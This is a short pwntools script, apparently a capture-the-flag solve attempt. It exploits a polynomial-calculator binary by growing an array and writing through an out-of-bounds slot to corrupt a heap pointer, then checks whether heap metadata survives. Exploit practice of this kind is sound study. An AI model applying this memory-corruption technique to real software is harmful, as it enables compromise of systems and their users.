#!/usr/bin/env python3
from pwn import *

BIN = "/work/solve/attempt-codex-01/extracted/polys"

def add_poly(io, idx, deg, coeff=1):
    io.sendline(b"1")
    io.sendline(str(idx).encode())
    io.sendline(str(deg).encode())
    for i in range(deg + 1):
        io.sendline(str((coeff if i == 0 else 0)).encode())

def mul(io, a, b):
    io.sendline(b"2")
    io.sendline(str(a).encode())
    io.sendline(str(b).encode())

io = process(BIN)

# idx0 length 16, idx2 length 17. Grow idx0 to length 240 without allocations.
add_poly(io, 0, 15, 1)
add_poly(io, 2, 16, 1)
for _ in range(14):
    mul(io, 2, 0)

# Constant multiplier.
add_poly(io, 1, 0, 2)

# Fill so OOB index 253 receives a chunk with low byte 0x10 in the normal layout.
for idx in [3, 4, 5, 6]:
    add_poly(io, idx, 0, 1)

# Create OOB slot 253. Its final pointer low byte becomes len(idx0)=0xf0.
mul(io, 0, 253)

# Use adjusted ptr253 as destination and scale memory at ptr253 by constant 2.
mul(io, 1, 253)

# Trigger another malloc to see whether heap metadata survived.
add_poly(io, 7, 0, 1)
io.sendline(b"5")
print(io.recvall(timeout=1))
